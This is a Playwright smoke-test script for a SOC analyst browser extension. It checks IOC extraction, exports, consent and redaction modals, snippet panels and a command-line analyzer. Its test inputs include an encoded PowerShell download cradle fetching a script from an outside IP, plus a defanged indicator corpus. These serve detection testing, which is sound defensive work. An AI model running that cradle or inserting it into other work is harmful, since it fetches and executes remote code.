#!/usr/bin/env node
'use strict';
// Real-browser smoke test: loads this checkout unpacked into Chromium through
// Playwright and drives popup.html, the regex worker, the cmdline analyzer,
// exports, settings, the consent modal, Escape/undo and the content.js copy /
// snippet flows. Not part of `npm test` (needs a Chromium build).
//
// Usage: node scripts/smoke-real-browser.js [shotsDir] [probeFile]
//   Needs `playwright` resolvable (devDependency or NODE_PATH).
//   HEADED=1 to watch it.

const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');
const { chromium } = require('playwright');

const ROOT = path.resolve(__dirname, '..');
const SHOTS = path.resolve(process.argv[2] || path.join(ROOT, 'dist', 'smoke-shots'));
const PROBE = process.argv[3] || '';
fs.mkdirSync(SHOTS, { recursive: true });

const results = [];
const check = (name, ok, detail = '') => {
  results.push({ name, ok: !!ok, detail });
  console.log(`${ok ? '[PASS]' : '[FAIL]'} ${name}${detail ? ' :: ' + detail : ''}`);
};
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function probeCorpus() {
  const fallback = 'hxxp[:]//evil[.]com/a 1.2.3.4:4444 185.220.101.0/24 C:\\Users\\bob\\AppData\\Roaming\\svch0st.exe ' +
    'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd CVE-2024-3094 T1059 ' +
    'arn:aws:iam::123456789012:role/Admin s3://exfil-bucket/data ftp://files.evil.com/x.exe ' + 'a'.repeat(64);
  if (!PROBE || !fs.existsSync(PROBE)) return { text: fallback, n: 1 };
  const src = fs.readFileSync(PROBE, 'utf8');
  const m = /const cases = (\{[\s\S]*?\n  \});/.exec(src);
  if (!m) return { text: fallback, n: 1 };
  // eslint-disable-next-line no-new-func
  const cases = new Function(`return ${m[1]};`)();
  return { text: Object.values(cases).join('\n'), n: Object.keys(cases).length };
}

function startServer() {
  const html = '<!doctype html><html><head><title>smoke</title></head><body>' +
    '<p id="t">Indicators: 45.137.21.9 evil.example</p><textarea id="ta"></textarea></body></html>';
  const srv = http.createServer((req, res) => { res.writeHead(200, { 'content-type': 'text/html' }); res.end(html); });
  return new Promise((r) => srv.listen(0, '127.0.0.1', () => r(srv)));
}

// content.js needs host access to be injected outside a user gesture
// (activeTab is only granted by a real context-menu/toolbar click), so this
// phase loads a staged copy whose manifest adds http://127.0.0.1/* only.
async function contentPhase(origin) {
  const stage = fs.mkdtempSync(path.join(process.env.TMPDIR || os.tmpdir(), 'atk-smoke-ext-'));
  for (const f of fs.readdirSync(ROOT)) {
    if (['.git', 'node_modules', 'dist', 'tests', 'docs', 'screenshots', 'tools', 'scripts'].includes(f)) continue;
    fs.cpSync(path.join(ROOT, f), path.join(stage, f), { recursive: true });
  }
  const man = JSON.parse(fs.readFileSync(path.join(stage, 'manifest.json'), 'utf8'));
  man.host_permissions = (man.host_permissions || []).concat(['http://127.0.0.1/*']);
  fs.writeFileSync(path.join(stage, 'manifest.json'), JSON.stringify(man, null, 2));
  const profile = fs.mkdtempSync(path.join(process.env.TMPDIR || os.tmpdir(), 'atk-smoke-'));
  const ctx = await chromium.launchPersistentContext(profile, {
    channel: 'chromium', headless: !process.env.HEADED, viewport: { width: 1000, height: 700 },
    args: [`--disable-extensions-except=${stage}`, `--load-extension=${stage}`],
  });
  try {
    let [sw] = ctx.serviceWorkers();
    if (!sw) sw = await ctx.waitForEvent('serviceworker', { timeout: 15000 });
    const extId = sw.url().split('/')[2];
    const page = await ctx.newPage();
    await page.goto(`chrome-extension://${extId}/popup.html`);
    await page.waitForSelector('#iocInput');
    const web = await ctx.newPage();
    await ctx.grantPermissions(['clipboard-read', 'clipboard-write'], { origin });
    await web.goto(origin + '/');
    await web.bringToFront();
    await page.evaluate(() => new Promise((r) => chrome.storage.local.set({
      snippets: [{ id: 's1', name: 'Smoke snippet', content: 'SECRET-SNIPPET-BODY' }],
      socSettings: Object.assign({}, {}, { snippetSystemEnabled: true, rememberInput: true }),
    }, r)));
    const copy = await sw.evaluate(async (url) => {
      const tabs = await chrome.tabs.query({});
      const tab = tabs.find((t) => t.url && t.url.startsWith(url));
      if (!tab) return { error: 'tab not found' };
      return copyToClipboard('copied-by-smoke 45.137.21.9', tab);
    }, origin);
    const clip = await web.evaluate(() => navigator.clipboard.readText()).catch((e) => 'ERR ' + e.message);
    check('copy flow: content.js replies success after the write', copy && copy.success === true, JSON.stringify(copy));
    check('copy flow: clipboard holds the text', clip === 'copied-by-smoke 45.137.21.9', clip);
    const restricted = await sw.evaluate(() => copyToClipboard('x', { id: 999999, url: 'https://chromewebstore.google.com/detail/x' }));
    check('copy flow: restricted page reports failure', restricted && restricted.success === false, JSON.stringify(restricted));

    // Synthetic (untrusted) shortcut from page JS must do nothing.
    await web.evaluate(() => {
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'l', code: 'KeyL', ctrlKey: true, altKey: true, bubbles: true }));
    });
    await sleep(300);
    const synth = await web.evaluate(() => !!document.querySelector('soc-toolkit-ui') && document.body.innerText.includes('Smoke snippet'));
    check('synthetic Ctrl+Alt+L from page JS is ignored', !synth);
    await web.click('#t');
    await web.keyboard.press('Control+Alt+KeyL');
    await sleep(500);
    const shadow = await web.evaluate(() => {
      const host = document.querySelector('soc-toolkit-ui');
      return {
        host: !!host,
        openRoot: host ? host.shadowRoot !== null : null,
        leaked: !!document.querySelector('.soc-snippet-list') || document.body.innerHTML.includes('SECRET-SNIPPET-BODY'),
      };
    });
    check('snippet panel renders in a closed shadow root', shadow.host && shadow.openRoot === false && !shadow.leaked, JSON.stringify(shadow));
    await web.screenshot({ path: path.join(SHOTS, 'content-snippet-panel.png') });
    await web.keyboard.press('Escape');
    await web.close();

  } finally {
    await ctx.close().catch(() => {});
    fs.rmSync(profile, { recursive: true, force: true });
    fs.rmSync(stage, { recursive: true, force: true });
  }
}

async function main() {
  const profile = fs.mkdtempSync(path.join(process.env.TMPDIR || os.tmpdir(), 'atk-smoke-'));
  const downloadsDir = path.join(SHOTS, 'downloads');
  fs.mkdirSync(downloadsDir, { recursive: true });
  const ctx = await chromium.launchPersistentContext(profile, {
    channel: 'chromium',
    headless: !process.env.HEADED,
    acceptDownloads: true,
    viewport: { width: 800, height: 600 },
    args: [`--disable-extensions-except=${ROOT}`, `--load-extension=${ROOT}`],
  });
  const srv = await startServer();
  const origin = `http://127.0.0.1:${srv.address().port}`;
  try {
    let [sw] = ctx.serviceWorkers();
    if (!sw) sw = await ctx.waitForEvent('serviceworker', { timeout: 15000 });
    const extId = sw.url().split('/')[2];
    check('service worker running', !!extId, sw.url());
    const swErrors = [];
    // Service-worker console is not exposed per-worker; check lastError-free startup below.

    const popupUrl = `chrome-extension://${extId}/popup.html`;
    const errors = [];
    const watch = (page, label) => {
      page.on('console', (m) => { if (m.type() === 'error') errors.push(`${label}: ${m.text()}`); });
      page.on('pageerror', (e) => errors.push(`${label} pageerror: ${e.message}`));
    };

    // ---------- load + tabs + screenshots ----------
    const page = await ctx.newPage();
    watch(page, 'popup');
    await page.goto(popupUrl);
    await page.waitForSelector('#iocInput');
    await sleep(1200);
    check('popup loads with zero console errors', errors.length === 0, errors.join(' | '));
    const tlds = await page.evaluate(() => (window.socToolkit || window.toolkit || {}).tlds?.size || null).catch(() => null);
    for (const tab of ['ioc', 'tools', 'snippets', 'settings']) {
      await page.click(`.tab-btn[data-tab="${tab}"]`);
      await sleep(250);
      const vis = await page.evaluate((t) => {
        const el = document.getElementById(`${t}-tab`);
        const btn = document.querySelector(`.tab-btn[data-tab="${t}"]`);
        return { shown: !!el && el.classList.contains('active') && el.offsetHeight > 0, sel: btn.getAttribute('aria-selected') };
      }, tab);
      check(`tab ${tab} renders`, vis.shown && vis.sel === 'true', JSON.stringify(vis));
      await page.screenshot({ path: path.join(SHOTS, `desktop-${tab}.png`) });
    }

    // ---------- probe corpus ----------
    await page.click('.tab-btn[data-tab="ioc"]');
    const corpus = probeCorpus();
    await page.fill('#iocInput', corpus.text);
    const t0 = Date.now();
    await page.click('#analyzeBtn');
    await page.waitForFunction(() => document.querySelectorAll('#iocResults .ioc-item[data-value]').length > 0, null, { timeout: 15000 }).catch(() => {});
    await sleep(800);
    const summary = await page.evaluate(() => {
      const items = document.querySelectorAll('#iocResults .ioc-item[data-value]');
      return { n: items.length, stats: (document.getElementById('iocStats') || {}).textContent || '' };
    });
    check(`probe corpus (${corpus.n} cases) analyzed`, summary.n > 20, `${summary.n} rows in ${Date.now() - t0} ms; stats=${summary.stats.replace(/\s+/g, ' ').slice(0, 200)}`);
    check('no console errors after analyze', errors.length === 0, errors.join(' | '));
    await page.screenshot({ path: path.join(SHOTS, 'desktop-ioc-results.png') });
    const graph = await page.evaluate(() => {
      const el = document.getElementById('iocGraph');
      if (el) el.scrollIntoView();
      // eslint-disable-next-line no-undef
      const tk = typeof toolkit !== 'undefined' ? toolkit : null;
      return { nodes: tk && tk.graphNodes ? tk.graphNodes.length : 0, edges: tk && tk.graphEdges ? tk.graphEdges.length : 0, lowPriority: document.querySelectorAll('.ioc-item.low-priority').length, canvas: !!(el && el.querySelector('canvas')) };
    });
    await sleep(1500);
    // Low-priority rows (Allowlist, Internal, Reserved, Vendor, Cloud) stay out
    // of the graph by default; CDN and shared hosting stay in.
    check('IOC graph renders every IOC that is not low-priority (incl. new categories)', graph.canvas && graph.nodes === summary.n - graph.lowPriority, JSON.stringify(graph));
    await page.screenshot({ path: path.join(SHOTS, 'desktop-ioc-graph.png') });
    const wording = await page.evaluate(() => {
      const text = document.body.innerText + ' ' + Array.from(document.querySelectorAll('[title]')).map((e) => e.title).join(' ');
      return { risk: /risk score|high risk|known-good/i.test(text), labels: document.querySelectorAll('.ioc-item .context-badge').length };
    });
    check('no risk-score or known-good wording in the rendered popup; context labels present', !wording.risk && wording.labels > 0, JSON.stringify(wording));

    // ---------- exports ----------
    for (const fmt of ['csv', 'json', 'md', 'md-links', 'obsidian']) {
      try {
        const [dl] = await Promise.all([
          page.waitForEvent('download', { timeout: 5000 }),
          page.evaluate((f) => { document.querySelector(`#exportMenu [data-export="${f}"]`).click(); }, fmt),
        ]);
        const dest = path.join(downloadsDir, `export-${fmt}-${dl.suggestedFilename()}`);
        await dl.saveAs(dest);
        const body = fs.readFileSync(dest, 'utf8');
        let ok = body.length > 50;
        let detail = `${dl.suggestedFilename()} ${body.length} bytes`;
        if (fmt === 'json') { try { const j = JSON.parse(body); ok = ok && !!j; } catch (e) { ok = false; detail += ' invalid JSON'; } }
        if (fmt === 'obsidian' || fmt === 'csv') {
          const unknown = (body.match(/unknown/gi) || []).length;
          detail += `; "unknown" x${unknown}`;
        }
        check(`export ${fmt} produces a file`, ok, detail);
      } catch (e) {
        check(`export ${fmt} produces a file`, false, e.message.split('\n')[0]);
      }
    }

    // ---------- Escape / undo ----------
    await page.evaluate(() => document.activeElement && document.activeElement.blur());
    const before = await page.inputValue('#iocInput');
    await page.keyboard.press('Escape');
    await sleep(300);
    const cleared = await page.inputValue('#iocInput');
    const hasToast = await page.$('.undo-toast .undo-clear-btn');
    check('Escape clears and shows an Undo toast', cleared === '' && !!hasToast);
    if (hasToast) { await hasToast.click(); await sleep(400); }
    const restored = await page.inputValue('#iocInput');
    const rowsBack = await page.evaluate(() => document.querySelectorAll('#iocResults .ioc-item[data-value]').length);
    check('Undo restores input and results', restored === before && rowsBack > 0, `rows=${rowsBack}`);

    // ---------- consent modal keyboard (Ask AI) ----------
    await page.evaluate(() => new Promise((r) => chrome.storage.local.remove(['socConsent'], r)));
    const openModal = async () => {
      await page.evaluate(() => { document.getElementById('askAiBtn').click(); });
      await page.waitForFunction(() => document.getElementById('consentModal').style.display === 'flex', null, { timeout: 3000 });
    };
    try {
      await openModal();
      const focusId = await page.evaluate(() => document.activeElement && document.activeElement.id);
      check('consent modal focuses Cancel by default', focusId === 'consentDenyBtn', focusId);
      await page.keyboard.press('Tab');
      await page.keyboard.press('Tab');
      await page.keyboard.press('Tab');
      const afterTabs = await page.evaluate(() => document.activeElement && document.activeElement.id);
      check('Tab is trapped inside the consent modal', ['consentDenyBtn', 'consentAllowBtn', 'consentCloseBtn'].includes(afterTabs), afterTabs);
      await page.focus('#consentDenyBtn');
      await page.keyboard.press('Enter');
      await sleep(200);
      const denied = await page.evaluate(() => new Promise((r) => chrome.storage.local.get(['socConsent'], (x) => r({ shown: document.getElementById('consentModal').style.display, c: x.socConsent || null }))));
      check('Enter on Cancel closes without consent', denied.shown === 'none' && !(denied.c && denied.c.askAi), JSON.stringify(denied));
      await openModal();
      await page.keyboard.press('Escape');
      await sleep(200);
      const afterEsc = await page.evaluate(() => ({ shown: document.getElementById('consentModal').style.display, input: document.getElementById('iocInput').value.length }));
      check('Escape closes consent modal without clearing analysis', afterEsc.shown === 'none' && afterEsc.input > 0, JSON.stringify(afterEsc));
      await openModal();
      await page.focus('#consentAllowBtn');
      const pagesBefore = ctx.pages().length;
      await page.keyboard.press('Enter');
      await sleep(800);
      const granted = await page.evaluate(() => new Promise((r) => chrome.storage.local.get(['socConsent'], (x) => r(x.socConsent || null))));
      check('Enter on Allow grants Ask-AI consent', granted && granted.askAi === true, JSON.stringify(granted));
      // f-redact: after consent, Ask AI shows the redaction preview; nothing is
      // copied or opened until the analyst confirms.
      const preview = await page.evaluate(() => {
        const m = document.getElementById('askAiPreviewModal');
        const box = m && m.querySelector('textarea, pre');
        return { shown: m && getComputedStyle(m).display !== 'none', len: box ? (box.value || box.textContent || '').length : 0 };
      });
      check('Ask AI opens the redaction preview after consent', preview.shown && preview.len > 0, JSON.stringify(preview));
      check('no AI tab opened before confirming the preview', ctx.pages().length === pagesBefore, String(ctx.pages().length - pagesBefore));
      await page.keyboard.press('Escape');
      await sleep(200);
      const closed = await page.evaluate(() => getComputedStyle(document.getElementById('askAiPreviewModal')).display === 'none');
      check('Escape cancels the redaction preview', closed, String(closed));
      for (const p of ctx.pages().slice(pagesBefore)) await p.close().catch(() => {});
    } catch (e) {
      check('consent modal keyboard flow', false, e.message.split('\n')[0]);
    }
    await page.bringToFront();

    // ---------- tools: regex worker + cmdline ----------
    await page.click('.tab-btn[data-tab="tools"]');
    await page.evaluate(() => {
      document.querySelectorAll('[id^="toolCardBody_"]').forEach((b) => { b.style.display = ''; b.hidden = false; });
    });
    await page.fill('#regexTextInput', 'a'.repeat(34) + '!');
    const rt0 = Date.now();
    await page.fill('#regexPatternInput', '(a+)+$');
    // The UI thread must stay responsive while the worker backtracks.
    const pingMs = await page.evaluate(() => new Promise((r) => { const s = performance.now(); setTimeout(() => r(performance.now() - s), 0); }));
    await page.waitForFunction(() => /time|timed|too long|500/i.test(document.getElementById('regexStatus').textContent), null, { timeout: 5000 }).catch(() => {});
    const regexStatus = await page.textContent('#regexStatus');
    check('regex (a+)+$ times out in the worker without freezing the popup', /time|timed|too long|500/i.test(regexStatus) && pingMs < 200 && Date.now() - rt0 < 4000,
      `status="${regexStatus.trim()}" ui-ping=${pingMs.toFixed(0)}ms total=${Date.now() - rt0}ms`);
    await page.fill('#regexPatternInput', '(\\d+)\\.(\\d+)');
    await page.fill('#regexTextInput', 'ver 10.20 & <b>');
    await sleep(700);
    const regexOk = await page.evaluate(() => ({ s: document.getElementById('regexStatus').textContent, r: document.getElementById('regexResults').textContent }));
    check('regex worker returns matches for a sane pattern', /10/.test(regexOk.r) && !/&amp;/.test(regexOk.r), `${regexOk.s.trim()} | ${regexOk.r.replace(/\s+/g, ' ').slice(0, 120)}`);

    const cradle = "IEX (New-Object Net.WebClient).DownloadString('http://45.137.21.9/a.ps1')";
    const enc = Buffer.from(cradle, 'utf16le').toString('base64');
    await page.fill('#cmdLineInput', `powershell.exe -NoP -W Hidden -enc ${enc}`);
    await page.click('#cmdLineAnalyzeBtn');
    await sleep(600);
    const cl = await page.evaluate(() => ({ v: document.getElementById('cmdLineVerdict').textContent, r: document.getElementById('cmdLineResults').textContent }));
    // No verdict or score: a summary of observed techniques, grouped by tactic.
    const tactics = await page.evaluate(() => Array.from(document.querySelectorAll('#cmdLineResults .cmdline-tactic')).map((g) => g.dataset.tactic));
    check('cmdline analyzer lists the encoded cradle by tactic, no verdict or score',
      /^Observed: \d+ techniques \(/.test(cl.v.trim()) && !/risk|score|malicious|suspicious/i.test(cl.v)
        && tactics.includes('Execution') && tactics.includes('Defense evasion') && /45\.137\.21\.9|a\.ps1/.test(cl.r),
      `summary="${cl.v.replace(/\s+/g, ' ').trim().slice(0, 100)}" tactics=${tactics.join(',')}`);
    const pivot = await page.evaluate(() => Array.from(document.querySelectorAll('#cmdLineResults .cmdline-hit-iocs'))
      .map((list) => Array.from(list.querySelectorAll('.cmdline-ioc-value')).map((v) => v.textContent))
      .find((vals) => vals.includes('http://45.137.21.9/a.ps1')) || []);
    check('cmdline pivot lists the decoded URL first in its finding', pivot[0] === 'http://45.137.21.9/a.ps1', pivot.join(' | '));
    await page.screenshot({ path: path.join(SHOTS, 'desktop-tools-cmdline.png') });

    await page.fill('#urlUnfurlInput', "DownloadString('http://45.137.21.9/a.ps1'); see (http://b.com/y).");
    await page.click('#urlExtractBtn');
    await sleep(200);
    const unfurl = await page.textContent('#urlUnfurlResults');
    check('URL tool Extract URLs trims quotes/parens', unfurl.includes('http://45.137.21.9/a.ps1') && !unfurl.includes("a.ps1'") && !unfurl.includes('/y)'), unfurl.replace(/\s+/g, ' '));
    check('no console errors after tools', errors.length === 0, errors.join(' | '));

    // ---------- settings round-trip ----------
    await page.click('.tab-btn[data-tab="settings"]');
    await page.fill('#abusechApiKey', 'smoke-abusech-key-123');
    await page.dispatchEvent('#abusechApiKey', 'change');
    const remember = await page.$('#rememberInputToggle');
    if (remember) { if (await remember.isChecked()) await page.evaluate(() => document.getElementById('rememberInputToggle').click()); }
    await sleep(400);
    await page.click('.tab-btn[data-tab="ioc"]');
    await page.fill('#iocInput', 'secret 8.8.8.8 forget-me.example');
    await page.click('#analyzeBtn');
    await sleep(500);
    await page.reload();
    await page.waitForSelector('#iocInput');
    await sleep(1000);
    const rt = await page.evaluate(() => new Promise((r) => chrome.storage.local.get(['abusechApiKey', 'socSettings', 'savedIOCInput'], (x) => r({
      field: document.getElementById('abusechApiKey').value,
      stored: x.abusechApiKey,
      remember: x.socSettings && x.socSettings.rememberInput,
      toggle: document.getElementById('rememberInputToggle').checked,
      saved: x.savedIOCInput || '',
      input: document.getElementById('iocInput').value,
    }))));
    check('abusechApiKey round-trips through storage into the field', rt.field === 'smoke-abusech-key-123' && rt.stored === 'smoke-abusech-key-123', JSON.stringify({ field: rt.field, stored: rt.stored }));
    check('remember-input off: toggle persists and input is not restored', rt.remember === false && rt.toggle === false && rt.input === '' && !rt.saved.includes('forget-me'), JSON.stringify({ remember: rt.remember, toggle: rt.toggle, input: rt.input, saved: rt.saved }));
    await page.evaluate(() => document.getElementById('rememberInputToggle').click());
    await sleep(200);
    await page.fill('#iocInput', 'keep 1.1.1.1 keep-me.example');
    await page.click('#analyzeBtn');
    await sleep(500);
    await page.reload();
    await page.waitForSelector('#iocInput');
    await sleep(1000);
    const rt2 = await page.evaluate(() => ({ input: document.getElementById('iocInput').value, toggle: document.getElementById('rememberInputToggle').checked }));
    check('remember-input on: input restored after reopen', rt2.toggle && rt2.input.includes('keep-me.example'), JSON.stringify(rt2));

    // ---------- side panel width ----------
    const panel = await ctx.newPage();
    watch(panel, 'panel');
    await panel.setViewportSize({ width: 360, height: 640 });
    await panel.goto(`${popupUrl}?panel=1`);
    await panel.waitForSelector('#iocInput');
    await sleep(1000);
    for (const tab of ['ioc', 'tools', 'snippets', 'settings']) {
      await panel.click(`.tab-btn[data-tab="${tab}"]`).catch(() => {});
      await sleep(250);
      const ov = await panel.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
      check(`side panel ${tab} fits 360px (no horizontal overflow)`, ov <= 1, `overflow=${ov}px`);
      await panel.screenshot({ path: path.join(SHOTS, `panel360-${tab}.png`) });
    }

    // Analyzed state: low-priority rows present and the bulk bar visible
    // (rows selected). The tab content is the scroll container, so measure it
    // and every element's right edge as well as the document.
    await panel.click('.tab-btn[data-tab="ioc"]');
    await panel.fill('#iocInput', fs.readFileSync(path.join(ROOT, 'tools', 'store-assets', 'sample-alert-v0.7.txt'), 'utf8'));
    await panel.click('#analyzeBtn');
    await panel.waitForFunction(() => document.querySelectorAll('#iocResults .ioc-item[data-value]').length > 0, null, { timeout: 15000 }).catch(() => {});
    await sleep(600);
    await panel.evaluate(() => { const all = document.getElementById('selectAllIOCs'); if (all && !all.checked) all.click(); });
    await sleep(200);
    for (const w of [320, 360, 400, 480, 560]) {
      await panel.setViewportSize({ width: w, height: 640 });
      await sleep(250);
      const m = await panel.evaluate(() => {
        const de = document.documentElement;
        const tab = document.getElementById('ioc-tab');
        const footer = document.querySelector('.ioc-footer');
        const bulk = document.querySelector('.ioc-bulk-actions');
        let edge = 0;
        for (const el of tab.querySelectorAll('*')) {
          if (el.offsetParent === null) continue;
          edge = Math.max(edge, Math.round(el.getBoundingClientRect().right - window.innerWidth));
        }
        return {
          doc: de.scrollWidth - de.clientWidth,
          tab: tab.scrollWidth - tab.clientWidth,
          footer: footer ? footer.scrollWidth - footer.clientWidth : -1,
          edge,
          lowPriority: document.querySelectorAll('.ioc-item.low-priority').length,
          labels: document.querySelectorAll('.ioc-item .context-badge').length,
          selected: document.querySelectorAll('.ioc-select:checked').length,
          bulk: !!bulk && bulk.offsetWidth > 0,
        };
      });
      const ov = Math.max(m.doc, m.tab, m.footer, m.edge);
      check(`side panel analyzed results fit ${w}px (labelled rows, bulk bar)`, ov <= 1 && m.lowPriority > 0 && m.labels >= m.lowPriority && m.selected > 0 && m.bulk, JSON.stringify(m));
      await panel.screenshot({ path: path.join(SHOTS, `panel${w}-results.png`) });
    }
    await panel.close();

    await contentPhase(origin);
    check('no popup console errors overall', errors.length === 0, errors.join(' | '));
    void tlds; void swErrors;
  } finally {
    await ctx.close().catch(() => {});
    srv.close();
    fs.rmSync(profile, { recursive: true, force: true });
  }
  const failed = results.filter((r) => !r.ok);
  console.log(`\nSmoke: ${results.length - failed.length}/${results.length} passed; screenshots in ${SHOTS}`);
  process.exit(failed.length ? 1 : 0);
}

main().catch((e) => { console.error(e); process.exit(2); });
